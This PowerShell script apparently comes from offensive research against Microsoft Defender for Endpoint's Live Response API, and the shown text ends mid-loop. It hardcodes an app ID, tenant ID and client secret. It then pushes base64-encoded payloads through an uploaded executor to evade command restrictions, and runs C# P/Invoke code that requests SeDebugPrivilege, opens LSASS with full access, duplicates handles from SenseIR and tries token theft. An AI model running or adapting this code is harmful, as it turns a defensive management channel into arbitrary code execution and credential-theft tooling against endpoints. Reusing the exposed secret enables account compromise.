# ============================================================================
#   STRESS TEST ITERATION 6 - COMPREHENSIVE ALL-METHODS VERIFICATION
#
#   FINDINGS FROM ITER5:
#     - blackhat has Defender FULLY DISABLED (explains why techniques work there)
#     - ws4 has Defender FULLY ACTIVE
#     - LSASS access is IDENTICAL on both (PPL kernel-enforced, not Defender)
#     - B64 executor had encoding bug (UTF8 vs Unicode) - FIXED
#
#   THIS ITERATION:
#     1. Test ALL execution methods with context verification
#     2. Fix B64 encoding (use Unicode)
#     3. Expand bypasses: direct code via Args, multi-cmd, PutFile+RunScript
#     4. Advanced: LSASS alternate methods, parent handle duplication
#     5. Cross-check with events/alerts
#
#   Methods tested:
#     M1: Direct RunScript, HasParameters=false (no args)
#     M2: Direct RunScript, HasParameters=true (no args)
#     M3: Direct RunScript, HasParameters=true (with simple string arg)
#     M4: B64 executor via Args (FIXED encoding: Unicode not UTF8)
#     M5: Args as direct PS code (forbidden chars bypass)
#     M6: PutFile+RunScript chain (2 commands)
#     M7: Multi-command (2 RunScript in one API call)
#     M8: Advanced - LSASS handle duplication from parent
#     M9: Advanced - Self-inject + token steal
#     M10: Events/alerts cross-check
# ============================================================================

param(
    [string]$AppId = "38c8e1eb-13be-4d80-9310-728d782c1e37",
    [string]$TenantId = "a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9",
    [string]$ClientSecret = "wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD",
    [string]$MachineId = "0eb5275e814daed7bd60d139a48e9fed6bc61d56"  # ws4
)

[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$ErrorActionPreference = "Continue"
$scriptDir = Join-Path $PSScriptRoot "scripts"
$startTs = Get-Date -Format "yyyy-MM-dd HH:mm:ss"

Write-Host ""
Write-Host "================================================================" -ForegroundColor Cyan
Write-Host "  ITERATION 6 - ALL METHODS CONTEXT VERIFICATION" -ForegroundColor Cyan
Write-Host "  Target: ws4 ($MachineId)" -ForegroundColor Cyan
Write-Host "  Time: $startTs" -ForegroundColor Cyan
Write-Host "================================================================" -ForegroundColor Cyan

# ========================================================================
#  AUTH
# ========================================================================
$escapedSecret = [uri]::EscapeDataString($ClientSecret)
$tokenBody = "grant_type=client_credentials&client_id=$AppId&client_secret=$escapedSecret&resource=https://api.securitycenter.microsoft.com"
$tokenResponse = Invoke-RestMethod -Method POST -Uri "https://login.microsoftonline.com/$TenantId/oauth2/token" -Body $tokenBody -ContentType "application/x-www-form-urlencoded"
$token = $tokenResponse.access_token
Write-Host "[AUTH] Token acquired" -ForegroundColor Green

$authH = @{ "Authorization" = "Bearer $token" }
$jsonH = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }

# ========================================================================
#  HELPERS
# ========================================================================

function Upload-ScriptCurl {
    param([string]$FileName, [string]$FilePath, [string]$Token, [string]$HasParameters = "true")
    $curlArgs = @(
        '-sS', '-w', '\n%{http_code}',
        '-X', 'POST',
        '-H', "Authorization: Bearer $Token",
        '-F', "HasParameters=$HasParameters",
        '-F', 'OverrideIfExists=true',
        '-F', "file=@$FilePath;filename=$FileName",
        'https://api.securitycenter.microsoft.com/api/libraryfiles'
    )
    $curlOut = & curl.exe @curlArgs 2>&1
    $outStr = "$curlOut"
    # Check for 200/201 in response JSON
    $ok = ($outStr -match '"statusCode":\s*200' -or $outStr -match '"statusCode":\s*201' -or $outStr -match '"sha256"')
    return @{ OK = $ok; Raw = $outStr }
}

function Execute-AndWait {
    param(
        [string]$MachineId,
        [object]$Commands,  # single hashtable or array of hashtables
        [string]$Token,
        [int]$MaxWaitSec = 300,
        [int]$DownloadIndex = 0
    )
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }

    # Normalize to array
    if ($Commands -is [hashtable]) { $cmdArray = @($Commands) }
    else { $cmdArray = $Commands }

    $body = @{
        Commands = $cmdArray
        Comment = "iter6_$(Get-Date -Format 'HHmmss')"
    } | ConvertTo-Json -Depth 5

    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
            -Headers $headers -Method POST -Body $body
    } catch {
        $errBody = ""
        if ($_.Exception.Response) {
            try {
                $sr = New-Object System.IO.StreamReader($_.Exception.Response.GetResponseStream())
                $errBody = $sr.ReadToEnd()
            } catch {}
        }
        if ($errBody -match '"id":"([^"]+)"' -or "$_" -match "ActiveRequestAlreadyExists") {
            $existingId = if ($Matches -and $Matches[1]) { $Matches[1] } else { "" }
            Write-Host "    Active request exists - cancelling..." -ForegroundColor Yellow
            if ($existingId) {
                try {
                    Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$existingId/cancel" `
                        -Headers $headers -Method POST -Body '{}' -ErrorAction SilentlyContinue
                } catch {}
            }
            Start-Sleep -Seconds 15
            try {
                $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$MachineId/runliveresponse" `
                    -Headers $headers -Method POST -Body $body
            } catch {
                return @{ Status = "FAILED"; Output = "Cancel+retry failed: $_"; ActionId = "" }
            }
        } else {
            return @{ Status = "FAILED"; Output = "Submit failed: $_ | $errBody"; ActionId = "" }
        }
    }

    $actionId = $resp.id
    if (-not $actionId) { return @{ Status = "FAILED"; Output = "No action ID"; ActionId = "" } }
    Write-Host "    ActionID: $actionId" -ForegroundColor Gray

    $waited = 0
    while ($waited -lt $MaxWaitSec) {
        Start-Sleep -Seconds 5
        $waited += 5
        try {
            $status = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers
            if ($status.status -eq "Succeeded") {
                try {
                    $dlLink = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=$DownloadIndex)" -Headers $headers
                    $resultText = Invoke-RestMethod -Uri $dlLink.value
                    return @{ Status = "SUCCESS"; Output = $resultText; ActionId = $actionId; RawAction = $status }
                } catch {
                    return @{ Status = "SUCCESS_NO_DL"; Output = "DL failed: $_ | Cmds: $(($status.commands | ConvertTo-Json -Depth 3) -replace '\s+',' ')"; ActionId = $actionId }
                }
            } elseif ($status.status -eq "Failed" -or $status.status -eq "Cancelled") {
                $errInfo = if ($status.commands) { ($status.commands | ConvertTo-Json -Depth 3) } else { "" }
                return @{ Status = "FAILED"; Output = "Action $($status.status): $errInfo"; ActionId = $actionId }
            }
        } catch {}
        if ($waited % 30 -eq 0) { Write-Host "    Waiting... ${waited}s" -ForegroundColor Gray }
    }
    return @{ Status = "TIMEOUT"; Output = "Timed out after ${MaxWaitSec}s"; ActionId = $actionId }
}

function Run-AdvancedQuery {
    param([string]$Query, [string]$Token)
    $headers = @{ "Authorization" = "Bearer $Token"; "Content-Type" = "application/json" }
    $body = @{ Query = $Query } | ConvertTo-Json
    try {
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $body
        return @{ OK = $true; Results = $resp.Results; Stats = $resp.Stats }
    } catch { return @{ OK = $false; Error = "$_" } }
}

# ========================================================================
#  PHASE 1: UPLOAD SCRIPTS
# ========================================================================
Write-Host "`n[PHASE 1] Uploading scripts..." -ForegroundColor Yellow

# Context script - HasParameters=false version
$up1 = Upload-ScriptCurl -FileName "iter6_ctx_noparam.ps1" -FilePath "$scriptDir\iter6_context_simple.ps1" -Token $token -HasParameters "false"
Write-Host "  iter6_ctx_noparam (HasParam=false): OK=$($up1.OK)" -ForegroundColor $(if ($up1.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# Context script - HasParameters=true version (same content, different library setting)
$up2 = Upload-ScriptCurl -FileName "iter6_ctx_param.ps1" -FilePath "$scriptDir\iter6_context_simple.ps1" -Token $token -HasParameters "true"
Write-Host "  iter6_ctx_param (HasParam=true): OK=$($up2.OK)" -ForegroundColor $(if ($up2.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# B64 executor (already in library, re-upload to be safe)
$up3 = Upload-ScriptCurl -FileName "st3_b64exec.ps1" -FilePath "$scriptDir\st3_b64exec.ps1" -Token $token -HasParameters "true"
Write-Host "  st3_b64exec (B64 executor): OK=$($up3.OK)" -ForegroundColor $(if ($up3.OK) { "Green" } else { "Red" })
Start-Sleep -Seconds 10

# ========================================================================
#  PHASE 2: ALL EXECUTION METHODS
# ========================================================================
Write-Host "`n[PHASE 2] Testing ALL execution methods..." -ForegroundColor Yellow

$allResults = @{}

# --- M1: Direct RunScript, HasParameters=false, no args ---
Write-Host "`n  [M1] Direct RunScript (HasParam=false, no args)..." -ForegroundColor Cyan
$m1Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter6_ctx_noparam.ps1" }) }
$allResults["M1"] = Execute-AndWait -MachineId $MachineId -Commands $m1Cmd -Token $token
Write-Host "  M1: $($allResults['M1'].Status)" -ForegroundColor $(if ($allResults['M1'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M2: Direct RunScript, HasParameters=true, no args ---
Write-Host "`n  [M2] Direct RunScript (HasParam=true, no args)..." -ForegroundColor Cyan
$m2Cmd = @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter6_ctx_param.ps1" }) }
$allResults["M2"] = Execute-AndWait -MachineId $MachineId -Commands $m2Cmd -Token $token
Write-Host "  M2: $($allResults['M2'].Status)" -ForegroundColor $(if ($allResults['M2'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M3: Direct RunScript, HasParameters=true, with string arg ---
Write-Host "`n  [M3] Direct RunScript (HasParam=true, with Args='TESTARG123')..." -ForegroundColor Cyan
$m3Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "iter6_ctx_param.ps1" },
    @{ key = "Args"; value = "TESTARG123" }
) }
$allResults["M3"] = Execute-AndWait -MachineId $MachineId -Commands $m3Cmd -Token $token
Write-Host "  M3: $($allResults['M3'].Status)" -ForegroundColor $(if ($allResults['M3'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M4: B64 executor with context check payload (FIXED: Unicode encoding) ---
Write-Host "`n  [M4] B64 executor (FIXED Unicode encoding)..." -ForegroundColor Cyan
# Simple payload without C# here-strings to avoid encoding issues
$b64Payload = @'
Write-Output "=== B64_CTX ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID | User: $(whoami)"
Write-Output "Time: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
$p = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
$pp = Get-CimInstance Win32_Process -Filter "ProcessId=$($p.ParentProcessId)"
$gp = Get-CimInstance Win32_Process -Filter "ProcessId=$($pp.ParentProcessId)"
Write-Output "Self: PID=$PID $($p.Name)"
Write-Output "Parent: PID=$($p.ParentProcessId) $($pp.Name)"
Write-Output "Grandparent: PID=$($pp.ParentProcessId) $($gp.Name)"
Write-Output "LanguageMode: $($ExecutionContext.SessionState.LanguageMode)"
$privs = whoami /priv /fo csv | ConvertFrom-Csv
Write-Output "TotalPrivs: $($privs.Count)"
$sd = $privs | Where-Object { $_.'Privilege Name' -eq 'SeDebugPrivilege' }
Write-Output "SeDebug: $($sd.State)"
Write-Output "=== DONE ==="
'@
# FIXED: Use Unicode encoding to match the B64 executor's decoder
$b64str = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64Payload))
$m4Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
    @{ key = "Args"; value = $b64str }
) }
$allResults["M4"] = Execute-AndWait -MachineId $MachineId -Commands $m4Cmd -Token $token
Write-Host "  M4: $($allResults['M4'].Status)" -ForegroundColor $(if ($allResults['M4'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M5: Args as direct PowerShell code (forbidden chars bypass) ---
Write-Host "`n  [M5] Forbidden chars: PS code via Args..." -ForegroundColor Cyan
$m5Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "iter6_ctx_param.ps1" },
    @{ key = "Args"; value = "Write-Output M5_BYPASS_`$env:COMPUTERNAME; whoami; Get-Process lsass | Select-Object Id,ProcessName,HandleCount" }
) }
$allResults["M5"] = Execute-AndWait -MachineId $MachineId -Commands $m5Cmd -Token $token
Write-Host "  M5: $($allResults['M5'].Status)" -ForegroundColor $(if ($allResults['M5'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M6: PutFile + RunScript chain (2 commands in one request) ---
Write-Host "`n  [M6] PutFile + RunScript chain..." -ForegroundColor Cyan
$m6Commands = @(
    @{ type = "PutFile"; params = @(@{ key = "FileName"; value = "iter6_ctx_param.ps1" }) },
    @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter6_ctx_param.ps1" }) }
)
$allResults["M6"] = Execute-AndWait -MachineId $MachineId -Commands $m6Commands -Token $token -DownloadIndex 1
Write-Host "  M6: $($allResults['M6'].Status)" -ForegroundColor $(if ($allResults['M6'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M7: Multi-command (2x RunScript in one API call) ---
Write-Host "`n  [M7] Multi-command (2x RunScript)..." -ForegroundColor Cyan
$m7Commands = @(
    @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter6_ctx_noparam.ps1" }) },
    @{ type = "RunScript"; params = @(@{ key = "ScriptName"; value = "iter6_ctx_param.ps1" }) }
)
$allResults["M7_cmd0"] = Execute-AndWait -MachineId $MachineId -Commands $m7Commands -Token $token -DownloadIndex 0
Write-Host "  M7_cmd0: $($allResults['M7_cmd0'].Status)" -ForegroundColor $(if ($allResults['M7_cmd0'].Status -eq "SUCCESS") { "Green" } else { "Red" })
# Also get cmd1 output if first succeeded
if ($allResults["M7_cmd0"].ActionId) {
    try {
        $headers7 = @{ "Authorization" = "Bearer $token"; "Content-Type" = "application/json" }
        $dlLink7 = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($allResults['M7_cmd0'].ActionId)/GetLiveResponseResultDownloadLink(index=1)" -Headers $headers7
        $allResults["M7_cmd1_output"] = Invoke-RestMethod -Uri $dlLink7.value
    } catch { $allResults["M7_cmd1_output"] = "DL_FAILED: $_" }
}
Start-Sleep -Seconds 8

# --- M8: B64 executor with C# P/Invoke context check (FIXED encoding) ---
Write-Host "`n  [M8] B64 executor with P/Invoke PPL+LSASS check..." -ForegroundColor Cyan
# Build C# code as regular string (no here-strings to avoid encoding issues)
$b64AdvPayload = @'
$cs = "using System; using System.Runtime.InteropServices; public class Adv6 { " +
    "[DllImport(`"ntdll.dll`")] static extern int NtQueryInformationProcess(IntPtr h, int cls, ref int val, int len, ref int rl); " +
    "[DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p); " +
    "[DllImport(`"kernel32.dll`")] public static extern IntPtr GetCurrentProcess(); " +
    "[DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); " +
    "[DllImport(`"ntdll.dll`")] public static extern int RtlAdjustPrivilege(int p, bool e, bool t, ref bool pr); " +
    "public static string Check(int lPid) { string o = `"`"; " +
    "int ppl = 0, rl = 0; NtQueryInformationProcess(GetCurrentProcess(), 61, ref ppl, 4, ref rl); " +
    "o += `"SELF_PPL=0x`" + ((byte)(ppl & 0xFF)).ToString(`"X2`") + `"\n`"; " +
    "IntPtr lh = OpenProcess(0x1000, false, lPid); if (lh != IntPtr.Zero) { int lp = 0; " +
    "NtQueryInformationProcess(lh, 61, ref lp, 4, ref rl); o += `"LSASS_PPL=0x`" + ((byte)(lp & 0xFF)).ToString(`"X2`") + `"\n`"; CloseHandle(lh); } " +
    "bool prev = false; int adj = RtlAdjustPrivilege(20, true, false, ref prev); " +
    "o += `"SEDEBUG=0x`" + adj.ToString(`"X`") + `" prev=`" + prev + `"\n`"; " +
    "uint[] fl = { 0x1000, 0x0400, 0x0010, 0x0020, 0x001FFFFF }; " +
    "string[] nm = { `"QLIM`", `"QINFO`", `"VMRD`", `"VMWR`", `"ALL`" }; " +
    "for (int i = 0; i < fl.Length; i++) { IntPtr h = OpenProcess(fl[i], false, lPid); " +
    "int e = Marshal.GetLastWin32Error(); o += nm[i] + `"=`" + (h != IntPtr.Zero ? `"OK`" : `"F`" + e) + `" `"; " +
    "if (h != IntPtr.Zero) CloseHandle(h); } return o; } }"
Add-Type -TypeDefinition $cs -Language CSharp
$lsass = (Get-Process lsass).Id
Write-Output "=== B64_ADVANCED_CTX ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID | LSASS_PID: $lsass"
Write-Output ([Adv6]::Check($lsass))
Write-Output "=== DONE ==="
'@
$b64adv = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64AdvPayload))
$m8Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
    @{ key = "Args"; value = $b64adv }
) }
$allResults["M8"] = Execute-AndWait -MachineId $MachineId -Commands $m8Cmd -Token $token
Write-Host "  M8: $($allResults['M8'].Status)" -ForegroundColor $(if ($allResults['M8'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M9: B64 executor with handle duplication attempt ---
Write-Host "`n  [M9] B64: Handle duplication from parent (SenseIR)..." -ForegroundColor Cyan
$b64HandlePayload = @'
Write-Output "=== HANDLE_DUP_TEST ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID"
$cs = "using System; using System.Runtime.InteropServices; public class HndDup6 { " +
    "[DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p); " +
    "[DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); " +
    "[DllImport(`"kernel32.dll`", SetLastError=true)] public static extern bool DuplicateHandle(IntPtr src, IntPtr srcH, IntPtr tgt, out IntPtr tgtH, uint acc, bool inh, uint opts); " +
    "[DllImport(`"kernel32.dll`")] public static extern IntPtr GetCurrentProcess(); " +
    "[DllImport(`"ntdll.dll`")] static extern int NtQueryInformationProcess(IntPtr h, int cls, ref int val, int len, ref int rl); " +
    "public static string TestDup(int parentPid, int lsassPid) { string o = `"`"; " +
    "IntPtr ph = OpenProcess(0x0040, false, parentPid); " +
    "int pe = Marshal.GetLastWin32Error(); " +
    "o += `"PARENT_DUP_HANDLE(0x40)=`" + (ph != IntPtr.Zero ? `"OK`" : `"FAIL(`" + pe + `")`") + `"\n`"; " +
    "if (ph != IntPtr.Zero) CloseHandle(ph); " +
    "IntPtr ph2 = OpenProcess(0x1000, false, parentPid); " +
    "o += `"PARENT_QLIM=`" + (ph2 != IntPtr.Zero ? `"OK`" : `"FAIL`") + `"\n`"; " +
    "if (ph2 != IntPtr.Zero) CloseHandle(ph2); " +
    "IntPtr ph3 = OpenProcess(0x0400, false, parentPid); " +
    "o += `"PARENT_QINFO=`" + (ph3 != IntPtr.Zero ? `"OK`" : `"FAIL`") + `"\n`"; " +
    "if (ph3 != IntPtr.Zero) CloseHandle(ph3); " +
    "IntPtr selfH = GetCurrentProcess(); IntPtr dupH; " +
    "bool ok = DuplicateHandle(selfH, selfH, selfH, out dupH, 0x001FFFFF, false, 0); " +
    "o += `"SELF_DUP_ALL=`" + (ok ? `"OK(0x`" + dupH.ToString(`"X`") + `")`" : `"FAIL`") + `"\n`"; " +
    "if (ok && dupH != IntPtr.Zero) CloseHandle(dupH); " +
    "return o; } }"
Add-Type -TypeDefinition $cs -Language CSharp
$p = Get-CimInstance Win32_Process -Filter "ProcessId=$PID"
$ppid = $p.ParentProcessId
$lsass = (Get-Process lsass).Id
Write-Output "ParentPID: $ppid (SenseIR)"
Write-Output "LSASS PID: $lsass"
Write-Output ([HndDup6]::TestDup($ppid, $lsass))
Write-Output "=== DONE ==="
'@
$b64handle = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64HandlePayload))
$m9Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
    @{ key = "Args"; value = $b64handle }
) }
$allResults["M9"] = Execute-AndWait -MachineId $MachineId -Commands $m9Cmd -Token $token
Write-Host "  M9: $($allResults['M9'].Status)" -ForegroundColor $(if ($allResults['M9'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M10: B64 executor with token manipulation ---
Write-Host "`n  [M10] B64: Token impersonation + privilege escalation..." -ForegroundColor Cyan
$b64TokenPayload = @'
Write-Output "=== TOKEN_TEST ==="
Write-Output "Host: $env:COMPUTERNAME | PID: $PID"
$cs = "using System; using System.Runtime.InteropServices; public class Tok6 { " +
    "[DllImport(`"advapi32.dll`", SetLastError=true)] static extern bool OpenProcessToken(IntPtr h, uint acc, out IntPtr tok); " +
    "[DllImport(`"advapi32.dll`", SetLastError=true)] static extern bool DuplicateTokenEx(IntPtr exist, uint acc, IntPtr sa, int imp, int type, out IntPtr dup); " +
    "[DllImport(`"advapi32.dll`", SetLastError=true)] static extern bool ImpersonateLoggedOnUser(IntPtr tok); " +
    "[DllImport(`"advapi32.dll`")] static extern bool RevertToSelf(); " +
    "[DllImport(`"kernel32.dll`")] public static extern IntPtr GetCurrentProcess(); " +
    "[DllImport(`"kernel32.dll`")] public static extern bool CloseHandle(IntPtr h); " +
    "[DllImport(`"kernel32.dll`", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p); " +
    "public static string TestTokens(int lsassPid, int senseIrPid) { string o = `"`"; " +
    "IntPtr selfTok; bool ok1 = OpenProcessToken(GetCurrentProcess(), 0xF01FF, out selfTok); " +
    "o += `"SELF_TOKEN_ALL=`" + (ok1 ? `"OK`" : `"FAIL`") + `"\n`"; " +
    "if (ok1) { IntPtr dup; bool ok2 = DuplicateTokenEx(selfTok, 0xF01FF, IntPtr.Zero, 2, 1, out dup); " +
    "o += `"SELF_DUP_TOKEN=`" + (ok2 ? `"OK`" : `"FAIL`") + `"\n`"; " +
    "if (ok2) CloseHandle(dup); CloseHandle(selfTok); } " +
    "IntPtr lh = OpenProcess(0x0400, false, lsassPid); int le = Marshal.GetLastWin32Error(); " +
    "o += `"LSASS_QINFO=`" + (lh != IntPtr.Zero ? `"OK`" : `"FAIL(`" + le + `")`") + `"\n`"; " +
    "if (lh != IntPtr.Zero) { IntPtr lt; bool ok3 = OpenProcessToken(lh, 0x0002, out lt); " +
    "o += `"LSASS_TOKEN_DUP=`" + (ok3 ? `"OK`" : `"FAIL(`" + Marshal.GetLastWin32Error() + `")`") + `"\n`"; " +
    "if (ok3) CloseHandle(lt); CloseHandle(lh); } " +
    "if (senseIrPid > 0) { IntPtr sh = OpenProcess(0x0400, false, senseIrPid); int se = Marshal.GetLastWin32Error(); " +
    "o += `"SENSEIR_QINFO=`" + (sh != IntPtr.Zero ? `"OK`" : `"FAIL(`" + se + `")`") + `"\n`"; " +
    "if (sh != IntPtr.Zero) { IntPtr st; bool ok4 = OpenProcessToken(sh, 0x0002, out st); " +
    "o += `"SENSEIR_TOKEN_DUP=`" + (ok4 ? `"OK`" : `"FAIL(`" + Marshal.GetLastWin32Error() + `")`") + `"\n`"; " +
    "if (ok4) CloseHandle(st); CloseHandle(sh); } } " +
    "return o; } }"
Add-Type -TypeDefinition $cs -Language CSharp
$lsass = (Get-Process lsass).Id
$sir = (Get-Process SenseIR -ErrorAction SilentlyContinue | Select-Object -First 1).Id
if (-not $sir) { $sir = 0 }
Write-Output "LSASS=$lsass SenseIR=$sir"
Write-Output ([Tok6]::TestTokens($lsass, $sir))
Write-Output "=== DONE ==="
'@
$b64token = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64TokenPayload))
$m10Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
    @{ key = "Args"; value = $b64token }
) }
$allResults["M10"] = Execute-AndWait -MachineId $MachineId -Commands $m10Cmd -Token $token
Write-Host "  M10: $($allResults['M10'].Status)" -ForegroundColor $(if ($allResults['M10'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 8

# --- M11: Events check from inside VM ---
Write-Host "`n  [M11] Events check from inside VM..." -ForegroundColor Cyan
$b64EventsPayload = @'
Write-Output "=== EVENTS_CHECK ==="
# Recent Defender blocks
Write-Output "[DEFENDER_BLOCKS]"
try {
    $blocks = Get-WinEvent -LogName "Microsoft-Windows-Windows Defender/Operational" -FilterXPath "*[System[(EventID=1116 or EventID=1117)]]" -MaxEvents 10 -ErrorAction Stop
    foreach ($b in $blocks) {
        $ts = $b.TimeCreated.ToString("HH:mm:ss")
        $msg = $b.Message.Substring(0, [Math]::Min(200, $b.Message.Length))
        Write-Output "  [$ts] ID=$($b.Id) $msg"
    }
} catch { Write-Output "  $_" }
# Recent process creations by SenseIR
Write-Output "[SENSEIR_CHILDREN]"
try {
    $procs = Get-WinEvent -LogName "Security" -FilterXPath "*[System[EventID=4688]]" -MaxEvents 30 -ErrorAction Stop
    foreach ($p in $procs) {
        $xml = [xml]$p.ToXml()
        $parent = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq "ParentProcessName" }).'#text'
        if ($parent -match "SenseIR") {
            $ts = $p.TimeCreated.ToString("HH:mm:ss")
            $newProc = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq "NewProcessName" }).'#text'
            $cmd = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq "CommandLine" }).'#text'
            $elev = ($xml.Event.EventData.Data | Where-Object { $_.Name -eq "TokenElevationType" }).'#text'
            Write-Output "  [$ts] $newProc | Elev=$elev"
            if ($cmd) { Write-Output "    CMD: $($cmd.Substring(0, [Math]::Min(150, $cmd.Length)))" }
        }
    }
} catch { Write-Output "  $_" }
Write-Output "=== DONE ==="
'@
$b64events = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($b64EventsPayload))
$m11Cmd = @{ type = "RunScript"; params = @(
    @{ key = "ScriptName"; value = "st3_b64exec.ps1" },
    @{ key = "Args"; value = $b64events }
) }
$allResults["M11"] = Execute-AndWait -MachineId $MachineId -Commands $m11Cmd -Token $token
Write-Host "  M11: $($allResults['M11'].Status)" -ForegroundColor $(if ($allResults['M11'].Status -eq "SUCCESS") { "Green" } else { "Red" })
Start-Sleep -Seconds 5

# --- M12: Advanced Hunting - process events for THIS iteration ---
Write-Host "`n  [M12] Advanced Hunting: our executions..." -ForegroundColor Cyan
$procQuery = @"
DeviceProcessEvents
| where Timestamp > ago(30m)
| where DeviceName =~ "ws4"
| where InitiatingProcessFileName =~ "SenseIR.exe"
| project Timestamp, FileName, ProcessCommandLine, AccountName, ProcessIntegrityLevel, ProcessTokenElevation
| order by Timestamp desc
| take 20
"@
$allResults["M12"] = Run-AdvancedQuery -Query $procQuery -Token $token

# ========================================================================
#  PHASE 3: DUMP ALL RESULTS
# ========================================================================
Write-Host "`n[PHASE 3] Writing results..." -ForegroundColor Yellow
$outFile = Join-Path $PSScriptRoot "iter6_output.txt"
$out = @()
$out += "================================================================"
$out += "  ITERATION 6 - ALL METHODS CONTEXT VERIFICATION"
$out += "  Started: $startTs | Completed: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')"
$out += "================================================================"

foreach ($key in @("M1","M2","M3","M4","M5","M6","M7_cmd0","M8","M9","M10","M11")) {
    $r = $allResults[$key]
    $out += ""
    $out += "========== $key =========="
    $out += "Status: $($r.Status)"
    $out += "ActionID: $($r.ActionId)"
    $out += "--- Output ---"
    $out += "$($r.Output)"
    $out += "--- End $key ---"
}

# M7 cmd1 output
$out += ""
$out += "========== M7_cmd1 =========="
$out += "$($allResults['M7_cmd1_output'])"
$out += "--- End M7_cmd1 ---"

# M12 hunting results
$out += ""
$out += "========== M12_HUNTING =========="
$m12 = $allResults["M12"]
if ($m12.OK) {
    $out += "Results: $($m12.Results.Count) rows"
    foreach ($r in $m12.Results) {
        $out += "  $($r.Timestamp) | $($r.FileName) | $($r.ProcessIntegrityLevel) | $($r.ProcessTokenElevation)"
        $cmd = "$($r.ProcessCommandLine)"
        if ($cmd.Length -gt 200) { $cmd = $cmd.Substring(0,200) + "..." }
        $out += "    CMD: $cmd"
    }
} else { $out += "ERROR: $($m12.Error)" }
$out += "--- End M12 ---"

# ========================================================================
#  PHASE 4: COMPARISON TABLE
# ========================================================================
$out += ""
$out += "================================================================"
$out += "  CONTEXT COMPARISON ACROSS ALL METHODS"
$out += "================================================================"

function Extract-Val {
    param([string]$Text, [string]$Pattern, [string]$Default = "N/F")
    if ($Text -match $Pattern) { return $Matches[1] }
    return $Default
}

$methods = @("M1","M2","M3","M4","M8","M9","M10")
$out += ""
$out += "  Method | Status | PPL | Parent | SeDebug | LSASS_QLIM | LSASS_VMRD | LSASS_ALL | Privs"
$out += "  -------|--------|-----|--------|---------|------------|------------|-----------|------"
foreach ($m in $methods) {
    $r = $allResults[$m]
    $o = "$($r.Output)"
    $ppl = Extract-Val $o "SELF_PPL=0x(\S+)" "?"
    $parent = Extract-Val $o "Parent:.*?(\w+\.exe)" "?"
    $sd = Extract-Val $o "SeDebug\w*=(\S+)" "?"
    $qlim = Extract-Val $o "QLIM=(\S+)" "?"
    $vmrd = Extract-Val $o "VMRD=(\S+)" "?"
    $all = Extract-Val $o "ALL[_ACCESS]*=(\S+)" "?"
    $privs = Extract-Val $o "TOTAL_PRIVS=(\d+)" (Extract-Val $o "TotalPrivs:\s*(\d+)" "?")
